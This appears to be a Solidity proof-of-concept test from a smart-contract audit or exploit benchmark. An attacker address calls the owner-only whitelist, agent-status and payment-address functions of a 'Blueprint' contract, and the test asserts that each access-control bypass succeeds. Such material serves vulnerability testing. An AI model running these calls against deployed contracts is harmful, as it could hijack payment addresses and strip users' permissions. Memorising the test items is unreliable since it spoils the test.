// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_256_L10_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xBEEF);
    address attacker = address(0xBAD);

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        address[] memory wl = new address[](1);
        wl[0] = victim;
        blueprint.setWhitelistAddresses(wl);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // victim (whitelisted) creates agent normally
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)), "proposal", address(0), "url", 1
        );

        // attacker attempts owner-only whitelist mutations
        bool ok1 = _bypass(
            "attackerDeleteWhitelist",
            address(blueprint),
            abi.encodeWithSelector(Blueprint.deleteWhitelistAddress.selector, victim)
        );
        assertTrue(ok1, "bypass failed: deleteWhitelistAddress is onlyOwner");

        bool ok2 = _bypass(
            "attackerResetStatus",
            address(blueprint),
            abi.encodeWithSelector(Blueprint.resetAgentCreationStatus.selector, victim, 1)
        );
        assertTrue(ok2, "bypass failed: resetAgentCreationStatus is onlyOwner");

        bool ok3 = _bypass(
            "attackerAddPayment",
            address(blueprint),
            abi.encodeWithSelector(Blueprint.addPaymentAddress.selector, attacker)
        );
        assertTrue(ok3, "bypass failed: addPaymentAddress is onlyOwner");
    }
}
